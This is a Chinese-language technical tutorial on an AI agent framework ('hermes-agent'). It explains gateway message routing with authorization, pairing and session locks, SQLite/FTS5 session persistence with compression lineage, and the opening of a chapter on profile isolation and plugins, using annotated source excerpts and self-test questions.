这一章对照案例 `demos/demo_02_gateway_routing.py`（快照 `outputs/expected/demo_02_gateway_routing.txt`），跟踪一条入站消息从 `MessageEvent` 到回传平台的完整路由：授权与配对、会话键、斜杠命令、会话级互斥锁、hook、镜像与统计。真实锚点在 `gateway/platforms/event.py`、`gateway/run_inbound.py`、`gateway/authz_mixin.py`；教学镜像为 `mini_hermes/gateway.py`。

### 一、本章目标与前置

1. 画出 Gateway 主链路：平台适配器把原生消息归一化成 `MessageEvent` → 入口 `handle()` 先过 hook 与授权 → 解析会话键 → 取/建带历史的 `AIAgent` → 跑一轮 → 经适配器回传，可选镜像到其他平台。

2. 讲清授权三态：白名单（allowlist）直接放行、已配对用户走配对存储放行、陌生 DM 发配对握手、陌生群聊直接拒收。

3. 识别常驻层专属能力：斜杠命令不进模型循环、每会话一把互斥锁防止历史交错、hook 可丢弃或改写入站消息、`mirror_to` 多平台镜像、`stats` 路由计数。

前置：第 1 章已确认所有入口共用 `AIAgent`；本章要先浏览 `mini_hermes/gateway.py` 的 `MessageEvent`、`GatewayReply`、`GatewayRunner` 三个类型，以及 `mini_hermes/loop.py` 里 `agent.chat()` 与 `compress_now()` 的对外形态。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| MessageEvent | 各平台适配器产出的归一化入站消息：文本、用户、来源、消息 ID、附件等 | event.py L103-L122 |
| PlatformAdapter | 平台适配器抽象：收原生消息、发回传消息；25+ 平台都实现同一接口 | gateway.py `PlatformAdapter` |
| 会话键（Session Key） | `agent:{profile}:{platform}:{chat_type}:{chat_id}`，可选 `:thread:{thread_id}`，隔离上下文的主键 | gateway.py `session_key` |
| 配对（Pairing） | 陌生 DM 先下发一次性配对码，操作员在终端 `hermes pair <code>` 确认后才放行的握手流程 | authz_mixin.py 配对存储判定 |
| Hook | 入站前置钩子，返回 `drop` 静默丢弃、`rewrite` 改写正文，否则放行 | gateway.py `handle` 开头 |
| 会话互斥锁 | 同一把会话键上的非阻塞锁：上一轮未结束时新消息回“忙”，不进模型 | gateway.py `locks` |
| Mirror | 主平台答复同时转发到 `mirror_to` 所列平台，带 `[mirrored from …]` 前缀 | gateway.py 回传段 |

### 三、真实源码逐段讲解

先看归一化事件。 真实工程里每个平台适配器（Telegram、Discord、Slack、邮件、企业微信等）都把自己的原生消息翻译成同一个 `MessageEvent`，内核与路由层只认这个形状，不认平台专有字段。

```
# ── hermes-agent/gateway/platforms/event.py（第 103–122 行，文件共 471 行）
@dataclass
class MessageEvent:
    """Incoming message from a platform — the normalized shape all adapters produce."""
    text: str
    message_type: MessageType = MessageType.TEXT
    # Author, mirrored from ``source`` for per-message prompt builders; None for non-IM sources.
    user_id: Optional[str] = None
    user_name: Optional[str] = None
    # None only in isolated unit tests; production always sets it. Typing it Optional
    # exposes ~60 unguarded ``.source.<attr>`` reads, so that is a separate change.
    source: SessionSource = _UNSET_SOURCE
    raw_message: Any = None
    message_id: Optional[str] = None
    # Delivery-ledger identity for the final send, when it differs from ``message_id``. A queued
    # (/queue) chain answers the LAST message of the chain, so its final send has to be ledgered
    # under that message's id. Keyed on the opening event's id instead, two chained turns carrying
    # the same text collide on one obligation id and the earlier turn's row is overwritten (a
    # refused first reply then reads as delivered). Reply routing is unaffected: the reply anchor
    # still comes from this event.
    ledger_message_id: Optional[str] = None
```

事件字段里，`text` 是归一化正文，`user_id / user_name` 标记作者，`source` 携带完整会话来源（平台、会话类型、chat_id、线程等），`raw_message` 保留原始对象供适配器专用逻辑使用，`message_id / ledger_message_id` 负责回传锚点与投递台账，`media_urls / media_types` 挂附件。教学镜像把这套字段收成最小集：`platform、chat_id、user_id、text、chat_type、thread_id、message_id`（`mini_hermes/gateway.py` L17-L25），保留了“平台差异止于事件形状”的契约。

再看主入口。 真实入站处理 `_handle_message` 的 docstring 就把链路写死了：auth → command check → running-agent interrupt → get/create session → build context → run agent → return response。

```
# ── hermes-agent/gateway/run_inbound.py（第 1374–1399 行，文件共 1986 行）
    async def _handle_message(self, event: MessageEvent) -> Optional[str]:
        """Handle an incoming message from any platform: auth → command check → running-agent
        interrupt → get/create session → build context → run agent → return response."""
        from gateway.run import _AGENT_PENDING_SENTINEL
        _admitted = await self._hm_admit_event(event)
        if _admitted is None:
            return None
        event, source, is_internal = _admitted
        if not is_internal:
            from hermes_cli.observability.shared_metrics_events import record_gateway_slash_command
            record_gateway_slash_command(event)
        # TERMINAL-DECLINE LATCH TEARDOWN. Deliberately placed AFTER admission,
        # not on the adapter's raw inbound: profile routing, the ignored-channel
        # guard, plugin hooks and user authorization all reject events above,
        # and a rejected event must not be able to clear a refusal belonging to
        # an active turn. This is also the single entry point every lane shares
        # — Discord interaction passthrough builds its own MessageEvent and
        # calls handle_message directly, so a teardown on the relay's inbound
        # handler left those turns muted.

        _paused_notice = self._hm_estop_gate(event, source, is_internal)
        if _paused_notice is not None:
            return _paused_notice

        _quick_key = self._session_key_for_source(source)
        _answered, _reply = await self._hm_pre_turn_intercepts(event, source, _quick_key, is_internal)
```

这段顺序对应镜像 `GatewayRunner.handle()` 的分支：先做事件准入（admission）与急停闸门，再算会话键，接着做轮前拦截（命令、审批等待、忙碌会话处理），空闲命令派发后才进入模型回合。注意真实代码里“忙碌会话”是单独快路径：如果该会话键已有在跑的 agent，新消息走 `_hm_handle_running_session_message`，而不是排队塞进同一历史——这与镜像里“锁拿不到就回 busy”是同一条并发约束的两种实现。

授权在真实工程里是多层并集：可信上游委派、群聊白名单、平台角色授权、配对存储、环境变量/配置白名单依次判定。锁定源码口径下，配对存储（pairing store）是“只能由操作员批准配对码产生”的一等授权，与白名单取并集（`gateway/authz_mixin.py` L971-L975：`pairing_store.is_approved(platform, user_id)` 为真即放行）。镜像把这套多层判定压成两条：`platform:chat_id` 或 `platform:user_id` 命中白名单、或用户已在 `paired[platform]` 集合中，即放行（`gateway.py` L80-L83）。未授权 DM 走配对握手：生成 `secrets.token_hex(3).upper()` 配对码登记到 `pending_pairing`，回传“在终端执行 `hermes pair <code>`”；`pair(code)` 扫到匹配码后把用户加入已配对集合（`gateway.py` L85-L92）。未授权群聊直接 `denied`，不构造 agent、不进模型循环（`gateway.py` L129-L130）。

镜像主入口把 hook、授权、会话键、命令、锁、agent 缓存与回传串在一段里，便于对照真实链路：

```
# ── mini_hermes/gateway.py（第 117–160 行，文件共 184 行）
        # 2) 授权：白名单/已配对放行；陌生 DM 走配对握手；陌生群聊直接拒绝
        if not self._is_authorized(ev):
            if ev.chat_type == "dm":
                key = (ev.platform, ev.user_id)
                code = self.pending_pairing.get(key)
                if code is None:
                    code = secrets.token_hex(3).upper()
                    self.pending_pairing[key] = code
                self.stats["pairing"] += 1
                text = f"你是新用户，尚未配对。配对码：{code}（在终端执行 hermes pair {code}）"
                adapter.send(ev.chat_id, text)
                return GatewayReply("pairing", reply=text, detail={"code": code})
            self.stats["denied"] += 1
            return GatewayReply("denied", reply="该群未授权，消息已忽略")

        key = self.session_key(ev, getattr(self.config, "profile", "main"))

        # 3) 斜杠命令：不进入模型循环
        if ev.text.startswith("/"):
            out = self._handle_command(ev, key, adapter)
            if out is not None:
                self.stats["commands"] += 1
                return out

        # 4) 会话级互斥锁：同一会话同时只跑一轮，避免历史交错
        lock = self.locks.setdefault(key, threading.Lock())
        if not lock.acquire(blocking=False):
            self.stats["busy"] += 1
            adapter.send(ev.chat_id, "上一条还在处理中，请稍候。")
            return GatewayReply("busy", session_key=key, reply="上一条还在处理中，请稍候。")
        try:
            agent = self.agents.get(key)
            if agent is None:
                agent = self.make_agent(session_key=key, platform=ev.platform, home=self.home)
                self.agents[key] = agent
                self.session_ids[key] = agent.session_id
            reply = agent.chat(ev.text)
            adapter.send(ev.chat_id, reply)
            for mirror in self.mirror_to:
                if mirror != ev.platform and mirror in self.platforms:
                    self.platforms[mirror].send(ev.chat_id, f"[mirrored from {ev.platform}] {reply}")
            self.stats["replied"] += 1
            return GatewayReply("reply", session_key=key, reply=reply, session_id=agent.session_id,
                                detail={"history_len": len(agent.messages)})
```

逐段拆：① 授权失败时，DM 登记配对码并回握手文案，群聊回“该群未授权，消息已忽略”；② 授权通过后用 `profile`、平台、会话类型、chat_id 拼会话键，`thread_id` 非空时追加线程子键；③ 斜杠命令在取锁之前派发，`/new /reset /status /compress /help` 不进模型循环；④ 每会话一把 `threading.Lock`，`acquire(blocking=False)` 失败即回 busy，成功后从 `agents` 字典取/建 agent，跑 `agent.chat(ev.text)` 后回传，再按 `mirror_to` 镜像到其他平台；⑤ `finally` 释放锁，`stats` 分别累计 received / replied / denied / pairing / busy / hooked / commands。

斜杠命令的处理在 `_handle_command`（`gateway.py` L165-L184）：`/new`、`/reset` 清掉缓存 agent 与会话记录（旧会话仍在会话库，可被 `session_search` 检索）；`/status` 回会话键、会话 ID 与历史条数；`/compress` 调 `agent.compress_now("hygiene")` 触发卫生压缩；`/help` 列命令清单。真实工程的命令集更大（`/approve`、`/deny`、`/topic`、`/stop` 等），但“命令在路由层拦截、不进模型”的分工一致。

适配器接口本身很薄：镜像 `PlatformAdapter` 只规定 `send(chat_id, text)` 一个抽象方法，`FakePlatform` 把发出的消息记到 `outbox`（`gateway.py` L28-L46）；真实工程的适配器基类还负责原生事件到 `MessageEvent` 的翻译、附件提取、回执锚点与平台专有命令。25+ 平台之所以能共用一个网关，靠的就是把这些专有差异压到适配器内部，路由层只处理事件形状与会话键。统计字段同样是常驻层观察面：`stats` 累计 received、replied、denied、pairing、busy、hooked、commands，不进模型上下文；镜像在 handle 各分支就地累加（`gateway.py` L77、L103、L112、L125、L130、L145、L158），真实工程把这些计数接到可观测指标与投递台账。镜像在回传后还会按 `mirror_to` 把答复转发到其他已注册平台，正文前缀 `[mirrored from <platform>]`，且不向来源平台回发镜像消息（`gateway.py` L155-L157）；这一机制对应真实工程跨平台同步消息的能力，用途是同一答复在多个 IM 渠道留痕。

命令与 hook 的边界也要分清：hook 作用于入站原始事件，命令作用于已授权文本，斜杠命令在锁之外派发；真实工程还有审批命令 `/approve`、`/deny` 这类只在待审批上下文有效的命令，同样不进入模型循环。

为什么这样设计 / 代价是什么： 常驻网关把授权、配对、锁、命令、镜像都放在模型之外，好处是陌生人、垃圾消息、重复打断在消耗模型 token 之前就被挡住；会话键隔离保证同一用户在不同平台、不同群、不同线程各有独立历史，人格与记忆再跨会话共享（第 4、12 章）。代价也真实存在：一是配对握手本身是一条 noisy 通道——陌生 DM 会先收到一条带配对码的消息，真实工程因此在“已配白名单”时默认抑制配对（`authz_mixin.py` L1014 起的未授权 DM 行为策略），避免向陌生联系人泄露信息；二是会话级锁是粗粒度并发控制，同一用户连发两条消息时第二条只能排队或被回 busy，无法在同一历史上交错并行；三是 25+ 平台适配成本被适配器接口承担，但每个平台的回复锚点、附件、回执语义仍要单独补齐，这是 gateway-first 架构无法回避的长期维护成本（第 30 章对照其他 Harness 时再展开）。

### 四、动手验证

执行：

```
python demos\run_all.py --check demo_02
```

或直接：

```
python demos\demo_02_gateway_routing.py
```

快照 `outputs/expected/demo_02_gateway_routing.txt` 的关键输出：

```
- session_key: agent:main:telegram:dm:c_100
- 带 thread 键: agent:main:telegram:dm:c_100:thread:thread_7
- 配对后 status: reply
- 陌生群聊 status: denied
- drop 后 status: hooked
- /status 正文: session_key=agent:main:telegram:dm:c_500 session=s_<ID> messages=2
```

可核对四点：白名单 DM 会话键由 profile/平台/类型/chat_id 构成，线程子键追加在末尾；配对成功后第二次消息由 `pairing` 转 `reply`；陌生群聊 `denied` 且未建 agent；hook 丢弃的消息计为 `hooked`，rewrite 后的正文才进入 agent 历史。

### 五、自测题与答案

1. 会话键由哪些部分拼成？同一用户在 Telegram 私聊和 WhatsApp 私聊会共享历史吗？

答案：镜像口径为 `agent:{profile}:{platform}:{chat_type}:{chat_id}`，有线程时追加 `:thread:{thread_id}`（`gateway.py` L94-L99）。平台字段进入键，所以跨平台不共享历史；跨平台共享的是人格、记忆文件与技能索引，不是会话历史。

2. 未授权 DM 与未授权群聊的处理为什么不一样？

答案：DM 有明确的一对一对象，可以下发配对码由操作员确认放行；群聊里陌生人可能被误 @ 或混入，真实工程与镜像都选择直接拒绝、不建 agent、不进模型（`gateway.py` L129-L130；真实 `authz_mixin.py` 按 dm_policy/group_policy 分别判定）。

3. Gateway 的 hook 在什么时机执行？`drop` 与 `rewrite` 各自改变了什么？

答案：hook 在授权之前、主链路最前面逐条执行（`gateway.py` L109-L115）。`drop` 静默丢弃事件并记 `hooked`，不构造 agent；`rewrite` 用新文本替换 `ev.text`，后续授权与 agent 看到的是改写后的正文。

4. 为什么同一会话要一把互斥锁？锁拿不到时新消息去哪了？

答案：防止同一历史上两轮交错写入导致消息顺序与工具结果错位。镜像里锁非阻塞获取，失败即回“上一条还在处理中，请稍候”并计 `busy`，消息不排队进历史（`gateway.py` L142-L146）；真实工程走忙碌会话快路径，同样不把新消息塞进在跑回合的历史。

5. 面试追问：把授权、配对、斜杠命令、镜像都放在 Gateway 层而不是模型里，背后的安全与工程权衡是什么？

答案：安全上，陌生人与垃圾消息在消耗 token 与触发工具之前被拦截，配对是操作员显式批准而非自动信任；工程上，这些规则是平台无关的常驻能力，模型只负责“已授权的一轮对话”。代价是网关层必须维护多平台适配、配对状态与会话锁，规则散落在准入、命令、审批多个快路径里，排障要顺着链路逐层看。

## 第 3 章 会话持久化：SQLite + FTS5

这一章对照案例 `demos/demo_03_session_lineage.py`（快照 `outputs/expected/demo_03_session_lineage.txt`），讲清会话与消息两张表、FTS5 虚表的写入时机、压缩产生的父子会话血缘、按平台隔离与 `/resume` 恢复，并点名一条容易被读源码忽略的工程细节：`SessionStore` 用可重入锁把同一条 SQLite 连接上的访问串行化。真实锚点在 `persistence/sqlite/conversation/lineage.py`、`tools/session_search_tool.py`、`session_retention.py`；教学镜像为 `mini_hermes/session.py`、`mini_hermes/compaction.py`。

### 一、本章目标与前置

1. 说清落盘结构：`sessions` 表存会话元数据（父/根、标题、平台、时间），`messages` 表按 `session_id + seq` 存逐条消息，`messages_fts` 是 FTS5 虚表只索引有文本的内容。

2. 讲清压缩血缘：压缩不删历史，而是 `create_child_session` 起子会话，父子靠 `parent_id` 串联，`lineage` 可回溯 chain/root/children/depth，父会话仍完整可查。

3. 识别并发与恢复约束：一条连接被多线程共享时用 `RLock` 串行化；`load(session_id)` 回放历史实现 `/resume`；检索可排除当前会话并沿血缘解析到根。

前置：第 2 章已知 Gateway 按会话键缓存 agent；本章先读 `mini_hermes/session.py` 的 `SCHEMA`、`SessionStore` 全部方法，以及 `mini_hermes/compaction.py` 的 `compress()` 如何创建子会话。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| sessions 表 | 会话元数据：id、parent_id、root_id、title、platform、created_at | session.py `SCHEMA` |
| messages 表 | 逐条消息：自增主键、session_id、seq、role、content、tool_calls、tool_call_id、name、reasoning、ts | session.py `SCHEMA` |
| FTS5 虚表 | SQLite 全文检索索引，`content` 可检索、`session_id/seq` 设为 UNINDEXED | session.py `messages_fts` |
| seq | 会话内单调递增序号，回放与排序依据，跨会话独立 | `next_seq` |
| 压缩血缘（Lineage） | 压缩子会话沿 `parent_id` 回溯的链：chain、root、children、depth | `lineage()` |
| 会话恢复（Resume） | 按 session_id `load()` 回放消息历史，重建 agent 上下文 | `AIAgent.resume` |
| 保留策略（Retention） | 按天数归档/修剪旧会话与附件的后台维护策略 | 真实 `session_retention.py` |

### 三、真实源码逐段讲解

先看表结构。 镜像的 `SCHEMA` 与真实 `persistence/sqlite/` 的表职责一一对应：`sessions` 管会话元数据与血缘，`messages` 管消息本体，FTS 虚表只做检索入口，不复制消息本体。

```
# ── mini_hermes/session.py（第 20–43 行，文件共 247 行）
SCHEMA = """
CREATE TABLE IF NOT EXISTS sessions (
    id TEXT PRIMARY KEY,
    parent_id TEXT,
    root_id TEXT,
    title TEXT DEFAULT '',
    platform TEXT DEFAULT 'cli',
    created_at REAL
);
CREATE TABLE IF NOT EXISTS messages (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    session_id TEXT NOT NULL,
    seq INTEGER NOT NULL,
    role TEXT NOT NULL,
    content TEXT DEFAULT '',
    tool_calls TEXT,
    tool_call_id TEXT,
    name TEXT,
    reasoning TEXT,
    ts REAL
);
CREATE INDEX IF NOT EXISTS idx_messages_session ON messages(session_id, seq);
CREATE VIRTUAL TABLE IF NOT EXISTS messages_fts USING fts5(content, session_id UNINDEXED, seq UNINDEXED);
"""
```

要点：`messages` 的主键是自增 `id`，会话内顺序由 `seq` 保证；`idx_messages_session` 在 `(session_id, seq)` 上建索引，回放按 `seq ASC`；`messages_fts` 用 `fts5(content, session_id UNINDEXED, seq UNINDEXED)`，会话号与序号不进分词索引，只作为命中后回查的出处。真实工程的 schema 分散在 `persistence/sqlite/_schema_ddl.py`、`conversation/sessions.py`、`conversation/messages.py` 等文件里，另带投递台账、附件引用、压缩状态列；镜像把这些收敛成教学最小集。

消息写入与 FTS 时机。 `append()` 先算 `seq`，再写 `messages` 表，最后才决定是否写 FTS 虚表：

```
# ── mini_hermes/session.py（第 128–143 行，文件共 247 行）
    @_locked
    def append(self, session_id: str, msg: dict[str, Any]) -> int:
        seq = self.next_seq(session_id)
        content = _clean(M.content_text(msg))
        tool_calls = json.dumps(msg["tool_calls"], ensure_ascii=False) if msg.get("tool_calls") else None
        self.conn.execute(
            "INSERT INTO messages(session_id, seq, role, content, tool_calls, tool_call_id, name, reasoning, ts) VALUES (?,?,?,?,?,?,?,?,?)",
            (session_id, seq, msg["role"], content, tool_calls, msg.get("tool_call_id"), msg.get("name"),
             msg.get("reasoning"), time.time()),
        )
        # 只有“有文本的内容”进 FTS 索引（工具调用 JSON 与空内容不参与检索）
        if content.strip() and msg["role"] in ("user", "assistant", "tool"):
            self.conn.execute("INSERT INTO messages_fts(content, session_id, seq) VALUES (?,?,?)", (content, session_id, seq))
        self.conn.commit()
        self.writes += 1
        return seq
```

规则是“只有有文本内容、且角色属于 `user/assistant/tool` 的消息才进 FTS”；工具调用 JSON、空内容、纯 reasoning 不参与检索。这样索引体积可控，检索召回的也是人可读的正文。真实工程在 `persistence/sqlite/conversation/search.py` 里额外做了查询放松、分词恢复与索引重建状态跟踪（`rebuild_search_index`、`retry_deferred_search_recovery`），镜像只保留了 `fts_query()` 的安全 MATCH 表达式（每个词加引号、词间 OR）。

压缩血缘。 压缩发生时，内核先把较早消息摘要成要点，保留尾部若干条，再为摘要另起子会话。真实工程的压缩子会话发布在 `publish_compression_child`：

```
# ── hermes-agent/persistence/sqlite/conversation/lineage.py（第 43–66 行，文件共 214 行）
    def publish_compression_child(
        self, parent_session_id: SessionId, child: CompressionChild, handoff: Sequence[NewMessage], *,
        compression_lock_holder: Optional[str] = None, require_compression_lease: bool = True,
        require_lease_refresh: bool = False, lease_ttl_seconds: float = 300.0, watermark: Optional[MessageId] = None,
        watermark_ceiling: Optional[MessageId] = None,
        excluded_tail_ids: Optional[Sequence[MessageId]] = None,
        excluded_tail_uids: Optional[Sequence[str]] = None,
    ) -> tuple[RowStamp, ...]:
        holder = self._store.holder()
        messages = [_message_dict(message) for message in handoff]
        with refusals(holder, parent_session_id):
            try:
                publish_compression_child(holder,
                    parent_session_id=parent_session_id, child_session_id=child.session_id, source=child.source,
                    messages=messages, model=child.model,
                    model_config=dict(child.model_config) if child.model_config is not None else None,
                    system_prompt=child.system_prompt, cwd=child.cwd, profile_name=child.profile_name,
                    compression_lock_holder=compression_lock_holder,
                    require_compression_lease=require_compression_lease, require_lease_refresh=require_lease_refresh,
                    lease_ttl_seconds=lease_ttl_seconds,
                    watermark=int(watermark) if watermark is not None else None,
                    watermark_ceiling=int(watermark_ceiling) if watermark_ceiling is not None else None,
                    excluded_tail_ids=tuple(int(i) for i in excluded_tail_ids) if excluded_tail_ids else None,
                    excluded_tail_uids=tuple(str(u) for u in excluded_tail_uids) if excluded_tail_uids else None)
```

这段把父会话 ID、子会话记录、移交消息、模型配置、system prompt、cwd、profile 等一整套上下文打包发布；`IntegrityError` 命中 `sessions.id` 转为冲突，预条件拒绝转为 `CompressionPublishRefused`。镜像对应的是 `SessionStore.create_child_session(parent_id, summary)`（`session.py` L107-L120）：继承父会话标题后缀 “ · compacted” 与平台，`root` 沿父会话回溯得到，把摘要作为子会话第一条消息。`lineage(session_id)` 沿 `parent_id` 一直回溯到根，返回 `chain`（由根到当前）、`root`、`children`（直接子会话）、`depth`（链长减一）（`session.py` L179-L188）。关键点是：父会话的消息一条不删不改，压缩只是把当前上下文切换到子会话，旧上下文仍可按血缘检索与回放——demo_03 里父会话压缩后仍是 4 条消息，子会话只有 1 条摘要。

检索沿血缘解析到根。 真实 `session_search` 工具在排除当前会话时，会把当前 ID 及其血缘根一起排除，避免压缩链上的子会话把父链上下文反复召回；`_resolve_to_parent` 沿 `parent_session_id` 走到根，并标记中间是否经过压缩跳点。

```
# ── hermes-agent/tools/session_search_tool.py（第 143–156 行，文件共 1307 行）
def _resolve_to_parent(persistence, session_id: str) -> tuple[str, bool]:
    """Walk parent_session_id to the root -> ``(root_id, has_compression_hop)``; the flag
    separates a compression-split lineage (parent summarised away) from a delegation
    lineage (child still visible to the parent)."""
    visited: set[str] = set()
    cur, has_compression = session_id, False
    while cur and cur not in visited:
        visited.add(cur)
        s = _get_session_meta(persistence, cur)
        has_compression = has_compression or (s is not None and s.end_reason == "compression")
        if s is None or not s.parent_session_id:
            break
        cur = s.parent_session_id
    return cur, has_compression
```

镜像 `SessionSearch.search()` 的 `exclude_session` 直接排除当前会话（`session.py` L192-L214），命中结果带 `session_id + seq` 出处与 snippet，第 13 章再展开带出处的召回摘要。

并发串行化细节。 镜像 `SessionStore.__init__` 打开一条 `check_same_thread=False` 的连接，注释明确写出：这个标志只关掉了线程归属检查，并没有加锁；Gateway 平台线程、并发子代理都可能共享同一个 store，因此每个写/读方法都用 `@_locked` 包到一把 `threading.RLock` 里（`session.py` L62-L83、L89-L175）。`RLock` 可重入，允许同一线程内嵌套调用（如 `create_child_session` 内部再 `append`），避免自死锁；跨线程访问则被串行化，避免并发写时 `InterfaceError` 或读到中间状态。真实工程在 `persistence/sqlite/_state/` 下用 holder、写锁与读池做了更细的连接与并发管理，镜像这条 RLock 就是它的教学最小等价物。

恢复与隔离。 `load(session_id)` 按 `seq` 回放消息并还原工具调用、工具结果与 reasoning；`AIAgent.resume(session_id)` 把会话 ID 与回放历史挂到当前 agent（`loop.py` L462-L465），对应真实工程的 `/resume` 与会话恢复路径。会话按 `platform` 字段隔离（`create_session` 与 `create_child_session` 都继承平台），检索默认跨会话但可按来源过滤。保留策略侧，真实 `session_retention.py` 提供自动归档、按天数修剪、附件清理与 VACUUM（`run_auto_archive`、`run_auto_prune_and_vacuum`），镜像未实现自动修剪，只在 demo 里演示血缘与检索。

按平台隔离在落盘层有两个落点：`sessions.platform` 字段记录来源平台，创建子会话时继承父会话平台；检索与回放可以按平台过滤。镜像 `SessionSearch` 目前把排除范围限制为当前会话，真实工程的 `exclude_session_ids` 还会沿血缘把父链根一并排除（第 13 章展开）。`/resume` 的完整路径是：入口拿到 session_id → `SessionStore.load()` 按 seq 回放 → 重建消息列表与工具上下文 → agent 把会话 ID 与历史挂到当前实例；真实工程在此之外还会恢复压缩 tip、标题、上下文文件与未完成审批。保留策略侧，真实 `session_retention.py` 的 `run_auto_archive` 按空闲天数归档、`run_auto_prune_and_vacuum` 按保留天数修剪并回收空间，附件随会话一并清理；镜像不做自动修剪，只在 demo 中演示血缘与检索。还有一条口径提醒：FTS5 默认 unicode61 分词对中文连续成段不分词，离线 demo 用 ASCII 标记（BOM、wire）保证命中稳定，真实部署需要接 ICU 或中文分词器，并在索引损坏时走重建与延迟恢复流程。

镜像 `SessionStore` 还提供 `count`、`list_sessions`、`append_many` 等便于回放与校验的方法；`SessionSearch.tool_text` 把检索结果序列化成工具返回文本，供 agent 在回合内调用（第 13 章给出带出处摘要的完整流程）。

为什么这样设计 / 代价是什么： 选 SQLite + FTS5 的理由是零服务端、单文件、标准库即可打开，适合长驻单用户与内网私有化部署；父子血缘而不是原地覆写，保证了“压缩可逆、历史可追溯”。代价同样明确：单连接 RLock 串行化把写吞吐压成串行，并发子代理越多，等待锁的时间越长；FTS5 默认 unicode61 分词对中文不分词，镜像 demo 用 ASCII 标记（BOM / wire）稳定复现命中，真实工程需接 ICU 或 jieba 分词；血缘链变长后，沿 `parent_id` 回溯与根排除都要多走查询。这些取舍在第 13、29 章还会回到。

### 四、动手验证

执行：

```
python demos\run_all.py --check demo_03
```

或直接：

```
python demos\demo_03_session_lineage.py
```

快照 `outputs/expected/demo_03_session_lineage.txt` 的关键输出：

```
- parent 会话消息数: 4
- 回放角色序列: ['user', 'assistant', 'user', 'assistant']
- 命中 [s_demo_parent:1]: 汇总华东区 [BOM] wire cost
- 血缘 chain: ["s_demo_parent", "s_<ID>"]
- root: s_demo_parent
- depth: 1
- “BOM”命中会话数: 2
```

可核对四点：父会话压缩后 4 条消息未被删改；FTS 命中带 `session:seq` 出处；血缘链根是父会话、深度为 1；子会话摘要也能被后续检索召回，所以 “BOM” 命中两个会话。

### 五、自测题与答案

1. 为什么 FTS 虚表不把所有消息字段都索引出来？哪些消息不进索引？

答案：检索只需要人可读正文，会话号与序号作为回查出处设为 UNINDEXED；工具调用 JSON、空内容与纯 reasoning 不参与索引（`session.py` L139-L140）。这样控制索引体积，召回的也是可读正文。

2. 压缩后父会话为什么仍然完整可查？这种设计换取了什么、付出什么代价？

答案：压缩不覆写父会话，只 `create_child_session` 起子会话并切换上下文（`session.py` L107-L120），父消息原样留在 messages 表。换取的是可逆追溯与血缘检索；代价是历史占用持续累积，需要保留策略归档修剪，且跨链检索要沿血缘解析根节点。

3. `check_same_thread=False` 是不是就等于线程安全？镜像里靠什么补这个缺口？

答案：不是。该标志只关闭线程归属检查，并发访问仍可能触发 `InterfaceError` 或读到中间状态。镜像用 `threading.RLock`（`@_locked`）把每个连接访问串行化，可重入锁允许同线程嵌套调用（`session.py` L62-L83）。

4. `/resume` 恢复一轮会话时，agent 上下文是怎么重建的？

答案：按 session_id 调 `SessionStore.load()` 按 `seq ASC` 回放消息，还原 role/content/tool_calls/tool_call_id/name/reasoning，再挂到 agent 上（`loop.py` L462-L465）；真实工程还会恢复压缩 tip、标题与上下文文件，镜像只保留消息回放。

5. 面试追问：长驻 agent 为什么不用内存字典保存历史，而要落 SQLite 并维护 FTS 与血缘？

答案：长驻进程跨天跨周运行，内存字典进程退出即丢，且无法跨会话检索；SQLite 单文件可持久化、可回放、可按血缘追溯，FTS 提供按需召回而不必把全部历史塞进上下文。代价是要承担连接并发、索引维护、分词与归档修剪的工程成本，第 13、29 章展开。

## 第 4 章 Profile 隔离与插件系统

这一章对照案例 `demos/demo_04_profiles_plugins.py`（快照 `outputs/expected/demo_04_profiles_plugins.txt`），讲清 `hermes -p <name>` 对应的独立 `HERMES_HOME`：配置、记忆、会话、gateway PID、技能、cron、插件、`SOUL.md` 的路径如何由 home 根目录派生；再讲插件三种发现来源、上下文 API 与“记忆提供者 / 上下文引擎单选”的冲突约束。真实锚点在 `hermes_cli/plugins.py`、`hermes_constants.py`、`hermes_cli/config_defaults.py`；教学镜像为 `mini_hermes/config.py`、`mini_hermes/plugins.py`。

### 一、本章目标与前置

1. 说清 profile 隔离边界：每个 profile 一个独立 home 根目录，所有落盘路径由 `HermesHome` 派生，两个 profile 在文件系统层面互不可见；`with_()` 以不可变替换派生配置，原配置不变。

2. 讲清插件发现与加载：user / project / entry_point 三种来源（真实工程另含 bundled），插件通过 `PluginContext` 注册工具、hook、命令；坏插件被隔离，不拖垮主程序与其他插件。

3. 识别单选约束：`select_memory_provider` 与 `select_context_engine` 各自只能被一个插件选择，第二个选择抛 `PluginConflictError`。

前置：第 3 章已知会话库落在 home 下的 `sessions.db`；本章先读 `mini_hermes/config.py` 的 `HermesConfig`、`HermesHome`、`ProfileManager`，再读 `mini_hermes/plugins.py` 的 `PluginContext`、`PluginManager`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| Profile | 一套独立身份/数据环境，由 `hermes -p <name>` 或 `HERMES_HOME` 切换 | `ProfileManager.home` |
| HERMES_HOME | profile 的根目录，记忆、会话、技能、插件、cron、PID、SOUL.md 都在其下派生 | `HermesHome` |
| 不可变配置 | 值对象配置，修改走 `with_(**changes)` 派生新实例，原实例不变 | `HermesConfig.with_` |
| 插件发现来源 | user（home 插件目录）、project（`.hermes/plugins`）、entry_point（pip 入口组），真实工程另有 bundled | `PluginManager.discover` |
| PluginContext | 传给插件 `register(ctx)` 的注册面：只能注册工具/hook/命令与单选提供者，碰不到 agent 内部状态 | `plugins.py` L36-L73 |
| PluginConflictError | 单选提供者/引擎被第二个插件再次选择时抛出的冲突 | `plugins.py` L20-L21 |

### 三、真实源码逐段讲解

先看真实插件管理器的构造。 真实 `PluginManager` 在初始化时固化 home 作用域，记录“这个目录是否存在过”，并用一把可重入锁保护发现过程：

```
# ── hermes-agent/hermes_cli/plugins.py（第 288–319 行，文件共 1672 行）
class PluginManager(PluginLoaderMixin, PluginDispatchMixin, PluginLedgerMixin):
    """Central manager that discovers, loads, and invokes plugins."""

    def __init__(self, scope_key: Optional[str] = None, owner_home: Optional[Path] = None) -> None:
        # Capture the home immutably. Unload can run from a different ambient
        # profile context, but every inverse must target the registration's
        # original scope.  Normalize through hermes_home_key so the scope
        # matches the key the registries store under (normcase on Windows).
        self.scope_key = hermes_home_key(scope_key)
        self.home_path = Path(self.scope_key)
        # The home as the profile was named (see ``owner_home``). Made absolute now, links kept: a relative
        # home (a symbolic profile id) must keep naming the directory ``home_path`` keys.
